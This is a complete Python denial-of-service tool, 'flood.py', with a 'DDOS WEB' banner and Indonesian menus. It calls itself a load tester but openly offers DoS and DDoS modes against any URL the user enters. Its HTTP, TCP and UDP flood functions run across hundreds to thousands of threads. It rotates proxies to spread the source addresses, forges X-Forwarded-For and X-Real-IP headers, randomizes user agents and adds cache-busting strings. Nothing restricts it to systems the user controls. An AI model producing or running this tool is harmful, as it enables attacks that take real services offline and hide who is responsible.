#!/usr/bin/env python3
"""
flood.py — interactive HTTP/TCP/UDP load tester.

Flow:
  1. Banner "DDOS WEB" merah (ANSI, Termux-safe)
  2. Pilih mode: DoS / DDoS / dry-run / keluar
  3. Input port target
  4. Input URL target
  5. Pilih vektor: HTTP / TCP / UDP / MIX
  6. Input thread count
  7. Jalan sampai Ctrl-C, stats live tiap 2 detik

Dependencies: stdlib only. Termux-compatible (Python 3.9+).
Optional: pysocks untuk proxy socks5://.
"""

import random
import socket
import ssl
import string
import sys
import threading
import time
import urllib.parse
from pathlib import Path

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
]

_stop = threading.Event()
_lock = threading.Lock()
_stats = {"req": 0, "ok": 0, "err": 0, "bytes": 0, "start": time.time()}
_proxies: list[dict] = []


# ─── Banner ─────────────────────────────────────────────────────────────────

def print_banner():
    """ASCII banner 'DDOS WEB' merah, Termux-safe."""
    RED = "\033[1;31m"
    DIM = "\033[2;31m"
    RESET = "\033[0m"
    art = r"""
    ██████╗ ██████╗  ██████╗ ███████╗    ██╗    ██╗███████╗██████╗
    ██╔══██╗██╔══██╗██╔═══██╗██╔════╝    ██║    ██║██╔════╝██╔══██╗
    ██║  ██║██████╔╝██║   ██║███████╗    ██║ █╗ ██║█████╗  ██████╔╝
    ██║  ██║██╔══██╗██║   ██║╚════██║    ██║███╗██║██╔══╝  ██╔══██╗
    ██████╔╝██████╔╝╚██████╔╝███████║    ╚███╔███╔╝███████╗██████╔╝
    ╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝     ╚══╝╚══╝ ╚══════╝╚═════╝
    """
    border = "═" * 78
    print()
    print(f"{DIM}╔{border}╗{RESET}")
    for line in art.strip("\n").split("\n"):
        print(f"{RED}{line}{RESET}")
    print(f"{DIM}╠{border}╣{RESET}")
    print(f"{RED}{'  HTTP load tester  ·  DoS / DDoS  ·  Termux-ready  '.center(78)}{RESET}")
    print(f"{DIM}{'  v1.0  ·  python 3.9+  ·  stdlib only  '.center(78)}{RESET}")
    print(f"{DIM}╚{border}╝{RESET}")
    print()


# ─── Helpers ────────────────────────────────────────────────────────────────

def rstr(n: int) -> str:
    return "".join(random.choices(string.ascii_letters + string.digits, k=n))


def load_proxy_file(path: str) -> list[dict]:
    out = []
    for line in Path(path).read_text().splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        if line.startswith(("http://", "https://")):
            out.append({"type": "http", "url": line})
        elif line.startswith(("socks5://", "socks5h://")):
            out.append({"type": "socks5", "url": line})
        else:
            out.append({"type": "http", "url": "http://" + line})
    return out


def parse_url(url: str):
    p = urllib.parse.urlparse(url)
    if p.scheme not in ("http", "https"):
        raise ValueError(f"skema tidak didukung: {p.scheme}")
    host = p.hostname
    if not host:
        raise ValueError(f"tidak ada host di {url}")
    port = p.port or (443 if p.scheme == "https" else 80)
    path = p.path or "/"
    if p.query:
        path += "?" + p.query
    return p.scheme, host, port, path


# ─── Vektor serangan ────────────────────────────────────────────────────────

def http_flood(scheme, host, port, path, method="MIX"):
    """Satu request HTTP lengkap, socket baru tiap kali."""
    if method == "MIX":
        method = random.choices(["GET", "POST", "HEAD"], weights=[6, 3, 1])[0]
    ua = random.choice(UAS)
    xff = ".".join(str(random.randint(1, 254)) for _ in range(4))
    host_hdr = host if port in (80, 443) else f"{host}:{port}"
    qb = f"?_={int(time.time()*1000)}&r={rstr(6)}"
    buster = path + qb if "?" not in path else path + "&" + qb[1:]

    lines = [
        f"{method} {buster} HTTP/1.1",
        f"Host: {host_hdr}",
        f"User-Agent: {ua}",
        "Accept: */*",
        "Accept-Language: en-US,en;q=0.9",
        "Accept-Encoding: identity",
        "Connection: close",
        f"X-Forwarded-For: {xff}",
        f"X-Real-IP: {xff}",
        "Cache-Control: no-cache, no-store",
        "Pragma: no-cache",
    ]
    body = b""
    if method == "POST":
        body = rstr(4096).encode()
        lines.append("Content-Type: application/octet-stream")
        lines.append(f"Content-Length: {len(body)}")
    payload = ("\r\n".join(lines) + "\r\n\r\n").encode() + body

    proxy = random.choice(_proxies) if _proxies else None
    sock = None
    try:
        if proxy and proxy["type"] == "socks5":
            try:
                import socks
                pu = urllib.parse.urlparse(proxy["url"])
                sock = socks.socksocket()
                sock.set_proxy(socks.SOCKS5, pu.hostname, pu.port or 1080)
                sock.settimeout(5.0)
                sock.connect((host, port))
            except ImportError:
                sock = socket.create_connection((host, port), timeout=5.0)
        elif proxy and proxy["type"] == "http":
            pu = urllib.parse.urlparse(proxy["url"])
            sock = socket.create_connection((pu.hostname, pu.port or 8080), timeout=5.0)
            sock.sendall(f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n".encode())
            if b" 200 " not in sock.recv(4096).split(b"\r\n", 1)[0]:
                raise OSError("proxy CONNECT failed")
        else:
            sock = socket.create_connection((host, port), timeout=5.0)

        if scheme == "https":
            sock = ssl._create_unverified_context().wrap_socket(sock, server_hostname=host)

        sock.sendall(payload)
        recv = 0
        while True:
            try:
                c = sock.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            recv += len(c)
            if recv > 65536:
                break
        with _lock:
            _stats["req"] += 1
            _stats["ok"] += 1
            _stats["bytes"] += recv
    except Exception:
        with _lock:
            _stats["req"] += 1
            _stats["err"] += 1
    finally:
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass


def tcp_flood(host, port, size=8192):
    """Raw TCP: buka koneksi, kirim garbage, tutup cepat."""
    try:
        s = socket.create_connection((host, port), timeout=5.0)
        s.sendall(rstr(size).encode())
        with _lock:
            _stats["req"] += 1
            _stats["ok"] += 1
        s.close()
    except Exception:
        with _lock:
            _stats["req"] += 1
            _stats["err"] += 1


def udp_flood(host, port, size=1400):
    """UDP: kirim datagram random ke port target."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.sendto(rstr(size).encode(), (host, port))
        s.close()
        with _lock:
            _stats["req"] += 1
            _stats["ok"] += 1
    except Exception:
        with _lock:
            _stats["req"] += 1
            _stats["err"] += 1


# ─── Worker & stats ─────────────────────────────────────────────────────────

def worker_factory(vector, scheme, host, port, path):
    while not _stop.is_set():
        try:
            if vector == "HTTP" or (vector == "MIX" and random.random() < 0.7):
                http_flood(scheme, host, port, path)
            elif vector == "TCP" or (vector == "MIX" and random.random() < 0.5):
                tcp_flood(host, port)
            elif vector == "UDP":
                udp_flood(host, port)
            else:
                http_flood(scheme, host, port, path)
        except Exception:
            pass


def stats_printer(interval=2.0):
    prev = {"req": 0, "ok": 0, "err": 0, "bytes": 0}
    t_prev = time.time()
    while not _stop.is_set():
        time.sleep(interval)
        with _lock:
            snap = dict(_stats)
        dt = time.time() - t_prev
        print(
            f"  total={snap['req']:>8} ok={snap['ok']:>8} err={snap['err']:>8} "
            f"r/s={(snap['req']-prev['req'])/dt:>7.1f} "
            f"e/s={(snap['err']-prev['err'])/dt:>7.1f} "
            f"bw={(snap['bytes']-prev['bytes'])/dt/1024:>7.1f}KB/s",
            flush=True,
        )
        prev, t_prev = snap, time.time()


# ─── Menu interaktif ────────────────────────────────────────────────────────

def prompt(question, default=""):
    v = input(question).strip()
    return v if v else default


def main():
    if sys.stdin.isatty():
        print_banner()
    print("=" * 62)
    print("  PILIH FLOOD — DoS / DDoS runner")
    print("=" * 62)
    print("  [1] DoS  — satu mesin, banyak thread")
    print("  [2] DDoS — multi-IP via proxy rotation")
    print("  [3] Dry-run — tes target 1x, tidak flood")
    print("  [0] Keluar")
    mode = prompt("\n  Pilih mode [1/2/3/0]: ", "1")

    if mode == "0":
        sys.exit(0)

    port_in = prompt("  Port target [80/443/8080/custom]: ", "443")
    try:
        port = int(port_in)
    except ValueError:
        print("  port harus angka")
        sys.exit(2)

    url = prompt("  URL target (https://...): ", "")
    if not url:
        print("  URL wajib")
        sys.exit(2)
    try:
        scheme, host, url_port, path = parse_url(url)
    except Exception as e:
        print(f"  URL invalid: {e}")
        sys.exit(2)

    if url_port != port:
        print(f"  catatan: port URL={url_port}, dipakai port input={port}")

    print(f"\n  target: {scheme}://{host}:{port}{path}")

    print("\n  Vektor:")
    print("    [1] HTTP-flood")
    print("    [2] TCP-flood")
    print("    [3] UDP-flood")
    print("    [4] MIX (HTTP+TCP)")
    vec_in = prompt("  Pilih vektor [1-4]: ", "1")
    vector = {"1": "HTTP", "2": "TCP", "3": "UDP", "4": "MIX"}.get(vec_in, "HTTP")

    if mode == "2":
        print("\n  DDoS mode butuh proxy list (satu per baris).")
        print("  Contoh: http://1.2.3.4:8080 atau socks5://5.6.7.8:1080")
        pfile = prompt("  Path file proxy: ", "")
        if not pfile or not Path(pfile).exists():
            print("  file proxy tidak ditemukan — fallback ke DoS")
        else:
            _proxies.extend(load_proxy_file(pfile))
            print(f"  {len(_proxies)} proxy dimuat")

    th_in = prompt("\n  Jumlah thread [default 300]: ", "300")
    try:
        threads = max(1, min(2000, int(th_in)))
    except ValueError:
        threads = 300

    if mode == "3":
        print(f"\n  dry-run ke {host}:{port} …")
        t0 = time.time()
        before = dict(_stats)
        http_flood(scheme, host, port, path)
        dt = time.time() - t0
        after = dict(_stats)
        ok = after["ok"] > before["ok"]
        print(f"  hasil: ok={ok} elapsed={dt:.3f}s bytes={after['bytes']-before['bytes']}")
        sys.exit(0 if ok else 3)

    print(f"\n  mode={('DDoS' if mode == '2' else 'DoS')}  vektor={vector}  "
          f"thread={threads}  proxy={len(_proxies)}")
    go = prompt("  Mulai? [y/N]: ", "n")
    if go.lower() != "y":
        print("  dibatalkan")
        sys.exit(0)

    print(f"\n[!] menyerang {host}:{port} — Ctrl-C untuk berhenti\n")
    _stats["start"] = time.time()
    threading.Thread(target=stats_printer, daemon=True).start()

    workers = []
    for _ in range(threads):
        t = threading.Thread(
            target=worker_factory,
            args=(vector, scheme, host, port, path),
            daemon=True,
        )
        t.start()
        workers.append(t)

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] stop signal")
        _stop.set()

    for t in workers:
        t.join(timeout=2.0)

    with _lock:
        snap = dict(_stats)
    elapsed = time.time() - snap["start"]
    print(
        f"\n[+] selesai: total={snap['req']} ok={snap['ok']} err={snap['err']} "
        f"bytes={snap['bytes']} elapsed={elapsed:.1f}s "
        f"rate={snap['req']/max(elapsed,0.001):.1f} req/s"
    )


if __name__ == "__main__":
    main()
